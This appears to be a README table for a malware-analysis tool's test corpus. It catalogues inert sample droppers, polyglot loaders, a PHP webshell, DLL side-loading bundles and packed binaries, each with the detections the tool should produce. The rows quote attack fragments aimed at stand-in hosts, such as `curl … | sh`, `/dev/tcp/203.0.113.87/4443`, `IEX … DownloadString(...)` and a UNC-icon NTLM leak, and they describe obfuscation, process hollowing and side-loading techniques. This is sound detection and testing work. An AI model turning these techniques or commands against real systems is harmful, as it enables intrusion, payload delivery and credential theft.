| `vbscript/sample_dropper.vbs` | A `.vbs` that builds the stage-2 URL from `Chr()` codes and runs PowerShell through an `Execute()` wrapper. The string resolver recovers the URL and unwraps the `WScript.Shell.Run`. **VBScript** tab. |
| `vbscript/sample_encoded_dropper.vbe` | The *Factura 2026-0187* VBScript dropper run through Microsoft Script Encoder (`#@~^…==^#~@`). The own decoder restores it (length and checksum checked): `MSXML2.XMLHTTP` download of `http://cdn-update.example.net/files/factura_2026-0187.exe` saved to `%TEMP%` with `ADODB.Stream`, a `Run` key and `cmd.exe /c start`. With decode-vbe provisioned, the script's note says both decoded the same lines. |
| `batch/sample_dropper.bat` | A `.bat` using caret escaping (`p^o^w^e^r^shell`) + `set` indirection (`%a%%b%`) to hide a `powershell -enc` launch and a `certutil -urlcache` download. The batch deobfuscator resolves it; rules fire for PowerShell/LOLBin/download. **Batch** tab. |
| `hta/sample_loader.hta` | An `.hta` carrying **both** a VBScript block (`WScript.Shell.Run powershell …`) and a JScript block (`MSXML2.XMLHTTP` GET + `WScript.Shell.Run`). Exercises HTA container extraction into the VBScript **and** JavaScript engines at once. |
| `python/sample_dropper.py` | A `.py` dropper: `urllib.request.urlopen` of `198.51.100.23`, a `subprocess.Popen("powershell … -enc <Base64>", shell=True)` and an `exec(base64.b64decode(...))` wrapper. The light decoder peels the wrapper; rules fire for download, subprocess, LOLBin, exec and the attack chain. **Python** tab. |
| `python/sample_py_parent_args.py` | **Python stage that reads the dropper** (inert): the dropper writes `fct0187.py` and runs it with `__file__` as its argument; the stage reads `sys.argv[1]`, keeps the `#P:` lines and writes the decoded EXE. Expected: **Nested** — the stage (its `sys.argv` naming the sample above it), the EXE, the inert XWorm client; **C2**: `invoice-sync.example.net:7000`, `203.0.113.47:7000`. |
| `python/sample_py_drop_launch.py` | **Python dropper for *As the dropper runs it*** (inert): it writes an EXE and a DLL (base64 in the script) to `C:\Users\Public\FacturaViewer` and starts the EXE with `subprocess.Popen` and an argument. Expected: Nested children *wrote …\factura_viewer.exe* / *…\factlib.dll*; **Dynamic → ▶ Run in Dynamic (as the dropper does)** proposes `factura_viewer.exe` as main, `factlib.dll` next to it and the arguments `FACTURA20260187`. |
| `python/sample_py_ctypes_loader.py` | Python loader (inert) that talks to Windows through `ctypes`: hides its console, decodes a 4-byte "shellcode" (nop, nop, int3, ret) into `VirtualAlloc`'d memory and starts it with `CreateThread`, then hollows `RegAsm.exe`: `CreateProcessW` suspended, `VirtualAllocEx`, `WriteProcessMemory` of an inert PE, `ResumeThread`. Expected in **Dynamic** (extended mode, winmock): the calls in order, *would run 4 bytes of code*, dumps of the shellcode and of the PE written into RegAsm.exe; `other-scripts/sample_lua_ffi_hollow.lua` run the same way shows the LuaJIT `ffi` side. |
| `python/sample_pyc_py38_dropper.pyc` | A `.pyc` compiled by **CPython 3.8** — not the version running DocuTraceX — with the Factura 2026-0187 dropper: `import urllib.request as ur`, download of `http://cdn-update.example.net/invoice/factura-2026-0187.exe` to `C:\Users\Public`, a `Loader.run` that `Popen`s `cmd /c start`, and `exec(base64.b64decode(...))` of an inert print. Without pycdc, the **Python** tab shows the pseudo-source rebuilt by the own bytecode reader and the rules fire on it; with pycdc, the note compares both. |
| `python/sample_pyc_py27_dropper.pyc` | The same Factura 2026-0187 dropper compiled by **CPython 2.7**: `urllib2` download, `Popen` of `cmd /c start`, the Python 2 `exec base64.b64decode(...)` and `print` statements. The **Python** tab shows the pseudo-source rebuilt by the own bytecode reader (no pycdc needed). |
| `python/sample_pyc_py34_dropper.pyc` | The same Factura 2026-0187 dropper compiled by **CPython 3.4** (the 1/3-byte bytecode of 3.0–3.5, before wordcode): `urllib.request` download in a `with` block, `Popen` of `cmd /c start`, `exec(base64.b64decode(...))` of an inert print. The **Python** tab shows the pseudo-source rebuilt by the own bytecode reader (no pycdc needed). |
| `python/sample_dropper.pyc` | The same dropper **byte-compiled**. With **pycdc** provisioned it decompiles to source; otherwise the engine reconstructs the dotted calls (`urllib.request.urlopen`, `subprocess.Popen`…) and strings from the bytecode. Same findings, plus the recovered Python version. **Python** tab. |
| `windows-pe/sample_pyinstaller.exe` | A minimal **PyInstaller-frozen** `.exe`: a PE stub with a CArchive holding the dropper as an entry script. DocuTraceX finds the `MEI` cookie, unpacks the CArchive/PYZ, writes the module back as `.pyc` and analyses it — **PyInstaller** tab (version, entries), **Python** tab (the recovered code) and **Nested** tree. The PE also keeps its hashes/YARA/report. |
| `batch/sample_ioc_noise.bat` | Batch helper with real (inert) IOCs plus **IOC noise** in comments: oletools/colorlog self-URLs, garbage "paths" (`\x4d\x5a…` escapes, mostly non-ASCII components) a `DocuTraceX` install path and fake two-letter TLDs (`cfg.zz`, `row.qq`, `data.xx`, rejected once the IANA list is downloaded). It also carries paths with spaces (the Startup folder under `Start Menu`, a quoted `C:\Program Files\Billing Portal\inv viewer.exe`) that must come out whole, and prose ("paid at month end", "type of payment") that must not become *Command* IOCs; the `powershell …` command must stop at its own line. Only `billing-portal.example`, `accounts@billing-portal.example`, `C:\Users\Public\Documents\invoice_view.exe` and the Startup `.lnk` should appear in the IOCs tab. |
| `archives/dropper_bundle.zip` | A plain ZIP bundling the scripts, shortcuts and Python above (`.js`, obfuscator.io `.js`, `.ps1`, `.vbs`, `.bat`, `.hta`, `.pdf.lnk`, `.url`, `.msi`, `.py`, `.pyc`). Upload it to exercise the **recursive (nested)** path: each child is parsed/deobfuscated on its own, and the recovered URLs appear as the child's IOCs (Nested tab). |

## Polyglots, portable interpreters and script loaders

| File | What you should see |
| --- | --- |
| `html/sample_polyglot_python.html` | **An HTML page that is also a Python program** (the page sits in triple-quoted strings; around it `exec(zlib(base64(reversed)))`). **Polyglot**: *polyglot_html_py* (high) and the Python code becomes a child `….polyglot.py`, where the layer is peeled, the loader (`ctypes` `VirtualProtect` + `CFUNCTYPE`) flagged and its `b'…'` shellcode carved: a jmp stub, a loader **DLL** and an **EXE**, each cut to its real size — the ~100 KB of word-list / CSS **padding** behind the EXE is left out and named in the recipe. Inert: the second layer raises `SystemExit`, the PEs have no code. |
| `html/sample_polyglot_powershell.html` | Page inside a `<# … #>` block comment, PowerShell around it (`FromBase64String` + `IEX`): *polyglot_html_ps1* (high), code analysed by the PowerShell engine. Inert: `exit` first. |
| `hta/sample_polyglot_batch.hta` | The `<!-- :` batch + HTA hybrid: cmd runs the lines up to `-->`, which would re-open the file with `mshta "%~f0"`: *polyglot_html_bat* (high), batch analysed. Inert: `exit /b` first. |
| `html/sample_polyglot_jscript.html`, `…_lua.html`, `…_ruby.html`, `…_perl.html`, `…_autoit.html`, `…_autohotkey.html`, `…_tcl.html`, `…_shell.html`, `…_php.html` | The same trick in other languages: `/* */` (JScript), `--[[ ]]` (Lua), `=begin/=end` (Ruby), `__END__` (Perl), `#cs/#ce` (AutoIt), `/* */` in AutoHotkey syntax, `if 0 { }` (Tcl), a `: <<'PAGE'` here-document (shell), `<?php eval(base64_decode(…)) ?>` in a page (PHP, only reported when the PHP is suspicious). One *polyglot_html_<ext>* each (high when the code decodes / runs / downloads, medium otherwise); the code is analysed as a child (generic engine for the languages without their own). Inert: each exits first. |
| `archives/sample_portable_python_bundle.zip` | A folder with an **embeddable Python** (`pythonw.exe`, `python311.dll`, `python311.zip`, `python311._pth`), the Python polyglot as `notas.html` and `Abrir factura.bat` starting `pythonw.exe notas.html`. **Archive**: *embedded_interpreter_python* (high: windowless, launched by a file in the bundle, on a file that does not look like Python); `notas.html` peels down to the DLL and EXE as above. |
| `archives/sample_portable_node_bundle.zip` | `node.exe`, a `readme.txt` that is JavaScript and `abrir.vbs` running `node.exe readme.txt` hidden: *embedded_interpreter_nodejs* (high), naming `readme.txt`. |
| `other-scripts/sample_autoit_loader.au3` | An **AutoIt shellcode loader**: the stub + DLL + EXE as a `"0x…"` binary string, `VirtualAlloc` / `DllStructSetData` / `CallWindowProcW` through `DllCall`. **Script** engine: *script_shellcode_loader* (high); the DLL and EXE carved from the hex string. Inert: `Exit` first. |
| `other-scripts/sample_decoy_filler.au3` | **Decoy filler** (autoit). Inert: the same download (`https://factura-sync.example.net/pago.php?id=2026-0187`, built by one small helper that **is** called) buried under 80 decoy functions nothing calls (~98 % of the script). Expected: `autoit_resolved_download` and `autoit_decoy_code` (*…% of the script is code that never runs: 80 function(s) defined and never called*). |
| `other-scripts/sample_au3_drop_launch.au3` | **AutoIt dropper for *As the dropper runs it*** (inert): `FileOpen` / `FileWrite` of an EXE and a DLL (`Binary("0x…")`) to `@TempDir`, then `Run` of the EXE with an argument. Expected: Nested children *wrote <the victim's TEMP folder>\…*; the Dynamic plan runs `factura_viewer.exe` with `factlib.dll` and `FACTURA20260187`. |
| `other-scripts/sample_sh_drop_run_elf.sh` | **Shell dropper of a Linux program for *As the dropper runs it*** (inert): `echo <base64> \| base64 -d > /tmp/.factura_sync`, `chmod +x`, then `/tmp/.factura_sync --id FACTURA20260187`; the ELF's only code is `exit_group(0)`. Expected: Nested child *wrote /tmp/.factura_sync* (ELF); **Dynamic → ▶ Run in Dynamic (as the dropper does)** proposes `factura_sync` as main (Qiling) with the arguments `--id FACTURA20260187`. |
| `python/sample_mapped_payload.py` | A **Python loader without exec layers** (`VirtualAlloc` + `memmove` + `CFUNCTYPE`) whose `b'…'` literal is a jmp stub and an EXE **kept in memory layout** (sections at their RVAs, as a reflective loader maps it) with **2 MB of zero padding in its resources**. The literal is carved whole from the source; the EXE is **rebuilt as a file** (recipe `… → unmapped (memory layout → file)`: its imports read again) and **debloat** strips the resource padding (`Bloat in PE resources`, 2 MB → 2 KB) before the PE engines run. Inert: `raise SystemExit` first, the EXE has no code. |
| `windows-pe/sample_ahk_compiled.exe` | An **AutoHotkey script compiled with Ahk2Exe**: the source sits in the RCDATA resource `>AUTOHOTKEY SCRIPT<`. **Unpack**: detected as *AutoHotkey (compiled script, Ahk2Exe)*, the script recovered as `script.ahk` (*ahk_script*, medium) and analysed in **Nested** by the Script engine: *script_dll_load* (high: `DllCall(lib . "\Iniciar")` with `lib := "datos.bin"` resolved), *script_download*. Inert: no code in the EXE, the script exits first. |
| `archives/sample_portable_ahk_bundle.zip` | The **AutoHotkey side-loading** shape: `AutoHotkey.exe` renamed `updater_svc` (no extension; its version information still says AutoHotkey.exe), the script `notas_factura` (no extension, recognised **by content**) and the DLL it loads, `datos.bin`. **Archive**: *embedded_interpreter_autohotkey* (high: renamed, script without its extension, the script loads `datos.bin`'s export `Iniciar`); the script itself: *script_dll_load* (high). Inert: MZ stubs, the script exits first. |
| `archives/sample_dll_sideloading.zip` | **DLL side-loading** as Bumblebee and many loaders ship it: in `Factura_F-2026-1187/`, `VisorFacturas.exe` (signed-looking by an invented publisher, *Visor Facturas Example S.L.*; imports `version.dll`) next to an **unsigned `version.dll`** that is a proxy — its 17 version API exports forwarded to `C:\Windows\System32\version.*`, plus its own `Iniciar` — and `LEEME.txt`. **Archive**: *dll_sideloading* (high: imported system library name, signed program + unsigned DLL, proxy exports). Inert: the only code is `ret`, the certificate table never verifies. |
| `archives/sample_dll_sideloading_vendor.zip` | A **vendor** DLL with the program known to load it: in `Actualizador_Facturas/`, `GUP.exe` (an updater's name; signed-looking by an invented publisher) importing an **unsigned `libcurl.dll`**, plus `LEEME.txt`. Not a Windows name, so it needs the **HijackLibs catalogue** (downloaded at run time): *dll_sideloading* (high: listed host, signed program + unsigned DLL). Without the catalogue: nothing. Inert. |
| `other-scripts/sample_obfuscated_autoit.au3` | **Obfuscated AutoIt** in the style of real loaders: every string (DLLs, APIs, the URL, the IP) behind the script's **own decoder functions**. One is hex + XOR inside a junk state machine, the other dotted decimals minus a key. Numbers are written the way the decompiler prints them (`4294967196` = −100). **Script**: *script_strings_decrypted* (17 calls → `kernel32.dll`, `CreateProcessW`, `NtWriteVirtualMemory`, `amsi.dll`…), then on the decrypted code *script_process_injection*, *script_amsi_etw_patch*, *script_av_check*; `facturas-cdn.example` / `198.51.100.23` become IOCs. The AutoIt tab shows the decrypted code. Inert: `Exit` first. |
| `other-scripts/sample_php_webshell.php` | **PHP webshell resolved statically** (inert): `eval($g($f('…')))` with the decoder names built at run time (`'base'.'64_'.'decode'`, `strrev('etalfnizg')`); the second layer XORs a base64 string with `fx0187` in a loop and runs it with `@assert`; the third writes an MZ stub to `/tmp/.factura.exe`, pipes a download into `sh`, fetches a config and runs `$_POST['c']`. Expected: **Resolution** `base64 → inflate → eval`, then `base64 → xor(key k) → assert`, then the PE (`base64 → file_put_contents`) — one inside the other in **Nested**; downloads `…/inv/php-stage.sh` (*runs it as code*) and `…/inv/php-config.json`; a **dynamic call not resolved** (the web request `$_POST`). |
| `other-scripts/sample_perl_dropper.pl` | **Perl dropper** (inert): `eval decode_base64(…)` of a layer that writes a script with `open` + `print`, `eval`s a `pack('H*', …)` string (`wget … -O /tmp/.pl; chmod +x; run`), builds a command with `s///` for backticks (`curl … \| sh`) and opens an `IO::Socket::INET` to `203.0.113.87:4443`. Expected: the layers in **Nested**, the written `.pl`, three downloads / connections. |
| `other-scripts/sample_perl_array.pl` | **Perl with array elements** (inert): reads its own lines into an array (`my @l = <$fh>`) and builds two commands from array elements, concatenated (`$u[0] . $u[1]`) and interpolated (`"wget $w[0] $w[1]"`). Expected: **Resolution** with the downloads `https://billing-portal.example/inv/pl-array.sh` and `…/pl-array-2.bin`. |
| `other-scripts/sample_ruby_loader.rb` | **Ruby loader** (inert): `eval(Zlib::Inflate.inflate(Base64.decode64(…)))`; the layer decodes a number array with `map { \|c\| (c - k).chr }.join` into `instance_eval`, writes an MZ stub with `File.binwrite` and asks `Net::HTTP` for a config. Expected: `base64 → decompress → eval`, `number array d → sub(9) → eval`, the written file, two downloads. |
| `other-scripts/sample_lua_loader.lua` | **Lua loader** (inert): a XOR loop (`~ 0x37`) over a number table builds a chunk for `load(…)()`, which runs `os.execute('curl … \| sh')`, writes a file with `io.open():write` and `loadstring`s a reversed string. Expected: `number array d → xor(key k) → load`, `reverse → load`, the written `.lua`, a download. |
| `other-scripts/sample_tcl_loader.tcl` | **Tcl loader** (inert): `eval [zlib decompress [binary decode base64 …]]`; the layer runs `exec sh -c {curl … \| sh}`, writes a file with `open` + `puts`, asks `http::geturl` for a config and `exec`s `$env(FACTURA_NEXT)`. Expected: `base64 → zlib decompress → eval`, the `sh -c` stage, the written file, two downloads and a **dynamic call not resolved** (the environment variable). |
| `other-scripts/sample_lua_ffi_loader.lua` | **LuaJIT FFI loader resolved statically** (inert): `ffi.cdef` declares `VirtualAlloc` / `CreateThread`; a table of numbers XOR'd with 0x9B is decoded with `bit.bxor` into a string, copied with `ffi.copy` into `VirtualAlloc` memory and started with `CreateThread`; `ffi.load("urlmon").URLDownloadToFileA` fetches a second file. Expected: **Resolution** with a binary stage (`ffi C.CreateThread`: an `MZ` + text stub → **Nested**), the download of `https://factura-sync.example.net/lua.bin` saved to `C:\Users\Public\lua.bin`, and *script_shellcode_loader*. |
| `other-scripts/sample_lua_ffi_hollow.lua` | **LuaJIT process-hollowing loader whose payload is decoded by the script's own Lua code** (inert): the program sits in a string, symbols swapped for ten letters and reversed, then Base64 decoded bit by bit through `local bit = require("bit")`, then a printable-character rotation keyed by its first byte; `ffi.copy` puts it in memory and `CreateProcessW` (suspended) / `VirtualAllocEx` / `WriteProcessMemory` / `ResumeThread` hollow a .NET tool; on the way it hides its console and lists AMSI / ETW names. Eight decoy copies of a Lua 5.1 bytecode interpreter (opcode-name table + dispatcher) are defined and never called. Expected: Nested child *ffi.copy (a PE image into memory)* = inert PE32 stub (`inert DocuTraceX hollowing payload`); findings `script_process_injection`, `lua_resolved_stages`, `lua_decoy_code` (*80% of the script is code that never runs … including 8 embedded Lua bytecode interpreter(s)*). |
| `other-scripts/sample_shell_dropper.sh` | **Linux shell dropper** (inert): `echo … \| base64 -d \| gunzip \| sh`; the layer downloads `bot.x86` / `arm7` / `mips` in a loop (`wget -O`, `chmod +x`, run), pipes `openssl enc -d -aes-256-cbc -pbkdf2 -k …` into `bash`, writes a script with a here-document and runs it, and opens `/dev/tcp/203.0.113.87/4443`. Expected: `base64 → gzip → \| sh`, `base64 → aes-256-cbc(password …) → \| bash`, the written `.sh`, five downloads / connections. |
| `other-scripts/sample_applescript_dropper.applescript` | **macOS AppleScript dropper / stealer resolved statically** (inert). The curl command is glued from pieces (`"cu" & "rl"`); the host is reversed (`reverse of characters … as text`); the path is decoded by a handler of the script's own (a `repeat` loop with `ASCII character ((ASCII number c) - 1)`); the dropped file is named with `character id {…}`. A fake dialog asks for the password (`with hidden answer`) and passes it to `sudo` (`with administrator privileges`). A base64 second stage is decoded with `do shell script "echo … \| base64 -D"` and handed to `run script`, and another `run script` runs `osascript -e`. Expected: **Resolution** with the downloads `https://factura-sync.example.net/pago.php` (saved to `/tmp/.fsync`, made executable, run) and `…/b.php` (piped to `sh`), the password as a call not resolved, two `.applescript` stages in **Nested**; *script_password_prompt* (high) and *script_admin_shell*. |
| `other-scripts/sample_applescript_compiled.scpt` | **Compiled, run-only AppleScript** (inert). It is a synthetic `FasdUAS` container built by the generator, because there is no macOS to compile one: the header, typed literals (`utxt` + length + UTF-16BE) and the commands' event codes (`sysodlog` with `dtxt` / `htxt`, `sysoexec` with `badm`, `sysodsct`), with no source. DocuTraceX reads it without decompiling and writes a **reconstruction** (each literal, and the commands applied to the literals that look like their argument), which the AppleScript evaluator and the rules then read. Expected: kind *AppleScript (compiled, reconstructed)*, *applescript_compiled* (medium, run-only), the download of `https://factura-sync.example.net/pago.php` (saved to `/tmp/.fsync` and run), a `run script` stage that pipes `…/b.php` to `sh`, *script_password_prompt* and *script_admin_shell*. |
| `other-scripts/sample_sh_parent_args.sh` | **Shell stage that reads the dropper** (inert): the dropper writes `/tmp/.fct0187.sh` and runs `sh /tmp/.fct0187.sh "$0"`; the stage takes `tail -n +N "$1"` (the dropper's base64 tail), decodes it and runs it. Expected: **Nested** — the stage (its `$1` naming the sample above it) and the ELF; **C2**: Sliver (the inert Sliver-like ELF). |
| `other-scripts/sample_au3_parent_args.au3` | **AutoIt stage that reads the dropper** (inert): the dropper writes `fct0187.au3` (`FileOpen` + `FileWrite`, lines joined with `@CRLF`) and runs it with `@ScriptFullPath`; the stage reads `FileRead($CmdLine[1])`, cuts the URL after the `;U:` marker and calls `InetGet`. Expected: **Nested** — the stage (its `$CmdLine` naming the sample above it) and the finding *autoit_resolved_download* for `http://factura-sync.example.net/f0187/visor.exe`. |
| `other-scripts/sample_autoit_crypt.au3` | **AutoIt loader** (inert): an RC4 payload decrypted with `_Crypt_DecryptData` (key from `CryptDeriveKey` of the MD5 of `Factura0187`) copied into `VirtualAlloc` memory and run with `CallWindowProcW`; a reversed `Execute` (`Run("powershell -enc …")`); `InetGet` of a file it then runs; a `.vbs` written with `FileWrite`; `Execute` of a registry value. Expected: the "shellcode" (MZ stub, `Binary → decrypt (CryptDeriveKey) → DllStructSetData`), the PowerShell, the `.vbs`, a download and a **dynamic call not resolved** (`HKCU\\Software\\Factura0187`). |
| `other-scripts/sample_ahk_dropper.ahk` | **AutoHotkey dropper** (inert): a URL built by concatenation for `UrlDownloadToFile`, then `Run`; `ComObjCreate("WScript.Shell").Run` of PowerShell; `FileAppend` of a `.vbs`. Expected: the PowerShell stage, the written `.vbs` and a download *saved, then run*. |
| `other-scripts/sample_disguised_autoit.au3` | **A compiled AutoIt script named `.au3`**, with 8 KB of junk in front of the blob and the `AU3!EA06` marker repeated at the end (the shape AutoIt loaders such as DarkGate ship). **Content**: *disguised_binary* — not painted as code; the blob is carved out (`….piece1_0x1fdd.a3x`), decompiled by AutoIt-Ripper (the bundled copy when the portable Python has none) and its script analysed in **Nested**: *script_shellcode_loader*, and the DLL and EXE in its hex string. Inert. |
| `python/sample_disguised_pe.py` | A whole (inert) **PE named `.py`**: *disguised_binary*, no Python engine; the PE is analysed as a PE. |
| `other-scripts/sample_disguised_zip.pl` | A **ZIP named `.pl`**: *disguised_binary*; the ZIP is extracted and its entry analysed. |
| `other/sample_loader_factura.txt` | A **PowerShell loader saved as `.txt`** (the extension says nothing): the inert PE in a decimal `[byte[]]` array and a base64 stage run with `Invoke-Expression`, aimed at `aspnet_compiler.exe`. Its language is told **by the content**: only the **PowerShell** engine reads it (no VBScript / batch findings on PowerShell code), the PE lands in **Nested** as `decrypted_powershell-…exe`. The same text inside a ZIP or archive is read as PowerShell too (Nested: *read as powershell*). Inert. |
| `powershell/sample_embedded_pe.ps1` | **Junk with a PE in the middle**, named `.ps1`: *disguised_binary*; the PE is carved at its offset, cut to its headers' size, and analysed as a child. |
| `other-scripts/sample_autoit_loader.a3x` | The same loader **compiled to a standalone `.a3x`** (EA06: magic, `AU3!EA06`, one encrypted FILE entry with the Unicode source), the form Aut2Exe writes for `AutoIt3.exe file.a3x`. Recognised **by content** under any name: *autoit_a3x* (medium; high when it is not called `.a3x`); with AutoIt-Ripper provisioned the script is recovered and analysed in **Nested** (the loader finding and the DLL / EXE). Uploaded as `.au3`, the source itself goes through the **Script** engine at top level. |
| `archives/sample_portable_autoit_bundle.zip` | `AutoIt3.exe` **renamed** `svchost-update.exe` (its version information still says `AutoIt3.exe`), the compiled loader as `datos.dat` and `abrir.vbs` running one on the other hidden: *embedded_interpreter_autoit* (high: renamed, compiled script under another name, windowless, launched). Inert: MZ stub, the VBScript quits first. |

> The same engines run on these scripts wherever they hide — as a standalone upload, as an email/OLE attachment, or inside an archive — not only as loose files.

## Shortcuts and binaries

| File | What you should see |
| --- | --- |
| `shortcuts/sample_shortcut.pdf.lnk` | A `.lnk` disguised as a PDF (**double extension** `…pdf.lnk`) whose target is `cmd.exe` launching a hidden, Base64-encoded PowerShell stage. The **Shortcut** tab shows the target, arguments, working dir, icon and metadata; rules fire for the LOLBin target, the hidden window and the double extension, and the decoded `-enc` payload goes through the scripting engine (`IEX … DownloadString('http://198.51.100.23/a.ps1')` → PowerShell findings). |
| `shortcuts/sample_shortcut.url` | An Internet Shortcut whose `URL=` points to a **remote executable** over `file://203.0.113.47/…` (WebDAV/SMB) and whose `IconFile=` sits on a **UNC path** (forces SMB auth → NTLM hash theft). The **Shortcut** tab lists the URL/icon; rules fire for the remote-file target, the UNC-icon NTLM leak and the executable payload. |
| `installers/sample_installer.msi` | A Windows Installer (OLE/CFB). DocuTraceX decodes the mangled stream names, flags the **CustomAction**, **InstallExecuteSequence** and **Binary** tables, finds the **embedded Binary stream** (inert `MZ` stub), and mines `_StringData` — the PowerShell downloader it carries runs through the scripting engine (`IEX … DownloadString(…)`). **MSI** tab. |
| `installers/sample_portable_python_lure.msi` | **A trojanised vendor installer** (the shape of a trojanised vendor installer seen in 2026): the genuine installer (`facturas-setup4.8.1.msi`, a decoy) installed with msiexec while the package also installs an embeddable Python (`pythonw.exe`, `python311.dll`, `python311.zip`, `._pth`) and runs `pythonw.exe InstallNotes.html`. **MSI**: *msi_embedded_interpreter* and *msi_decoy_installer* (high). The decoy is a vendor installer whose builder DLL, Session-driven VBScript and icons raise nothing high; `python311.zip` is listed as the standard library. `InstallNotes.html` is an HTML page and a Python program at once (see the polyglot rows). Inert: the second layer raises `SystemExit`. |
| `installers/sample_dll_sideloading.msi` | An MSI installing `VisorFacturas.exe` and `version.dll` in the same folder (one component) and running the program at the end: *msi_dll_sideloading* (high). Inert. |
| `installers/sample_padded_installer.msi` | **Binary padding** (T1027.001) in an installer, as a real META stealer MSI did it: ~180 KB whose MSZIP CAB expands to a **101 MB** inert PE (one repeated byte in its overlay, just over the 100 MB per-file limit). The extraction recognises padding (one huge member, far more than the installer's own size), debloats it and analyses the ~6 KB binary in **Nested**; finding *installer_padded_file*. Needs 7-Zip and debloat. |
| `installers/sample_macos_pkg_install_scripts.pkg` | A **macOS installer package** (XAR, built by the generator; inert). The XAR and its gzip'd cpio `Scripts` / `Payload` open in **Nested**. The `preinstall` script downloads `https://factura-sync.example.net/pago.php` with curl and runs it, and the `postinstall` script shows an osascript dialog. The `Distribution` file's installer JavaScript calls `system.run`. Findings: *pkg_distribution_script* (high), *pkg_install_scripts* (medium, T1546.016), *pkg_info* (identifier `example.facturas.sync`) and the shell resolution of the download. Needs 7-Zip. |
| `linux-elf/sample_rust_elf` | An inert ELF laid out like a **Rust Linux locker**: its source paths back to back in `.rodata`. Binary → **Rust** tab: rustc 1.74.0, crates `tokio` (async runtime), `chacha20poly1305` (encryption), `walkdir` (walking the file system), `teloxide` (chat / C2 channel), build user `dev`, project `nas-locker` (`/home/dev/work/nas-locker/src/main.rs`, `src/crypt/files.rs`); findings *Rust crates for encryption and walking the file system (the shape of a locker)* and *for chat / C2 channel* (medium), *Build machine user*. |
| `linux-elf/sample_rust_stripped_agent` | A release Rust binary **without symbols** (rustc 1.97, opt-level 2, `strip=symbols`, source path remapped): the Factura 2026-0187 agent — XOR-decoded download from `198.51.100.23` with `Host: cdn-update.example.net`, the payload written to `/tmp`, an `@reboot` crontab line through `sh -c`. **Code** analysis: thousands of `fcn.*` functions; the summary splits them into author / std (and crates) by their panic Locations, and the automatic decompilation goes to the author's functions. Inert, never run. |
| ELF: **capa** and **Strings** | Every ELF gets capa (capabilities + ATT&CK; *the ELF does not say which OS it is for* → run as Linux, like these inert samples) and every ELF / Mach-O a **Strings** tab — the IOCs come from them even without the code analysis: `linux-elf/sample_elf_miner` gives `pool.invoice-mining.example`, `linux-elf/sample_elf_backdoor` gives `203.0.113.47`. |
| `linux-elf/sample_elf_upx` | An inert ELF (`exit(0)` and the campaign's strings) **packed with UPX**, the shape of UPX-packed Go and Linux implants. The ELF triage unpacks it statically with `upx -d` (finding *native_upx_unpacked*) and the real binary is analysed in **Nested**, with its `cdn-update.example.net` URL. Needs UPX in `tools/upx`. |
| `windows-pe/sample_upx_wiped.exe` | An inert PE packed with UPX and then "hardened" like a real Go dropper: section names replaced with junk bytes and every `UPX!` marker wiped. **Binary → Packer** names UPX *by layout* (empty first section, packed second section holding the entry point); `upx -d` refuses it, and the finding says the header was wiped. |

| `windows-pe/sample_packed.exe` | A valid PE32+ that **looks packed**: two `UPX`-named sections (one high-entropy, writable+executable) and no import table. The **Binary** tab shows the pefile triage (type, arch, subsystem, sections with entropy) and rules fire for the packer sections, the high entropy, the W+X flags and the entry point outside `.text`. Inert — it carries no code. **Packer / unpack** tab: UPX detected and **unpacking attempted** — with UPX provisioned `upx -d` runs and, since the UPX data is fake, fails cleanly (`failed`); on a real UPX/AutoIt/Inno/NSIS/SFX/Nuitka/Enigma binary the unpacked files appear in **Nested** (recipe `unpack → upx`) and are analysed recursively. |
| `windows-pe/sample_evb_packed.exe` | A program packed with **Enigma Virtual Box**: `.enigma1` / `.enigma2` sections and the `EVB\0` virtual file system. The PE triage detects *Enigma Virtual Box* and the own reader extracts `%DEFAULT FOLDER%`: `factura_2026-0187.dll` (MZ stub, aPLib-compressed in chunks), `plugins/visor.ini` (gate `https://cdn-update.example.net/gate.php`, backup `203.0.113.47:8443`, a `rundll32` line) and `plugins/leeme.txt`; they go to **Nested**. The own reader also **restores the packed program** (`.enigma1` / `.enigma2` removed, the import directory put back from EVB's copy at the start of `.enigma1`), written next to the files. With evbunpack provisioned the same files are compared, the restored program by its sections and directories. |
| `windows-pe/sample_nuitka_onefile.exe` | A Python program compiled with **Nuitka --onefile** for Windows: an inert PE32+ bootstrap (`NUITKA_ONEFILE_PARENT` strings) whose **RCDATA resource 27** holds the payload as Nuitka writes it (`KA` + `Y`, one zstd stream, UTF-16LE names, sizes and CRC32, size trailer). The PE triage detects *Nuitka onefile* and the own reader extracts `factura_2026-0187.exe` (the compiled program, MZ stub), `python313.dll` (MZ stub) and `config/visor.ini` (gate `https://cdn-update.example.net/gate.php`, backup `198.51.100.23:8443`); they go to **Nested**. With nuitka-extractor provisioned it runs next to it and the files are compared. |
| `windows-pe/sample_inno_new.exe` | An inert stand-in for an **Inno Setup 6.4+** installer: a valid PE stub with the loader offset table at **revision 2** and the `Inno Setup Setup Data (6.4.2)` marker, no payload. **Packer / unpack** tab: Inno Setup detected; innoextract 1.9 (which stops at Inno Setup 6.1) rejects it as *newer than it reads*, and the app falls back to **innounp** (2.71, Inno Setup up to 7.1). With innounp the attempt fails cleanly (there is no payload); on a real installer the files and `install_script.iss` (its `[Run]` entries and `[Code]`) appear in **Nested**, and the script is mined for IOCs. Without innounp the finding says so and points to *Diagnostics → Retry innounp*. |
| `windows-pe/sample_inno_header.exe` | An inert **Inno Setup 6.1** installer laid out as the real thing: a PE stub whose RCDATA holds the loader offset table (revision 1, CRC), then setup-0 — the 64-byte Setup ID and an LZMA1 block in CRC-checked 4 KiB chunks — with the [Setup] strings (AppName *Visor de Facturas*, AppPublisher *Suministros Iberia S.L.*, `{autopf}\VisorFacturas`, OutputBaseFilename `Factura_2026-0187_setup`), a compiled `[Code]` stand-in (`IFPS`: `DownloadTemporaryFile`, `Exec`, `https://cdn-update.example.net/files/factura_2026-0187.bin`) and the strings of a file / [Run] / Run-key entry (`{app}\factura_viewer.exe /bg`, `{tmp}\fac.dll`). No file to extract. **Packer / unpack**: Inno Setup detected; the *Inno Setup header (DocuTraceX reader)* block lists the header, the executables, paths and URLs; without innoextract / innounp (or when they fail) `install_script.iss` and `embedded/CompiledCode.bin` from the own reader appear in **Nested**, where the `[Code]` raises its download / execute findings. |
| `windows-pe/sample_sfx_rar_comment.exe` | An inert stand-in for a **WinRAR SFX** dropper whose RAR archive sits a little into the overlay, after the SFX comment (UTF-16 `*** … ***` with `Setup=` / `Silent=`): a PE stub with the WinRAR SFX strings, the comment, then a RAR marker block only. **Packer / unpack**: detected as *RAR SFX* (before, only an archive right at the start of the overlay was); 7-Zip finds nothing to extract. Seen on real RedLine droppers. |
